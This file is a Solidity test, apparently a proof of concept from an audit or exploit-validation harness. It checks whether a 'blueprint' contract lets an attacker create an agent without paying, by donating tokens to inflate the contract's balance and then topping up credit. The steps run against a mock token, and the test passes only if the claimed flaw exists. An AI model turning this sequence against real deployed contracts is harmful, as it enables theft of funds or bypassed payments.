// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9119_L10b1_r4 is ExhibitHarness {
    address attacker = address(0xBEEF);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
        mockToken.mint(attacker, 1_000_000e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _setup();

        vm.startPrank(attacker);
        // Euler-style donation: inflate the contract's token balance
        mockToken.transfer(address(blueprint), 900_000e18);
        mockToken.approve(address(blueprint), type(uint256).max);
        // Top up: userTopUpMp credited, but code never spends it against costs
        blueprint.userTopUp(address(mockToken), 100e18);
        vm.stopPrank();

        uint256 balBefore = mockToken.balanceOf(attacker);

        vm.prank(attacker);
        blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "https://server", address(mockToken)
        );

        // Claimed harm: attacker should pay nothing thanks to inflated top-up credit.
        // If the vulnerability exists, this assertion holds and the test passes.
        // If it does not exist (attacker is charged full cost), the test fails.
        assertEq(
            mockToken.balanceOf(attacker),
            balBefore,
            "attacker was charged despite top-up credit"
        );
    }
}

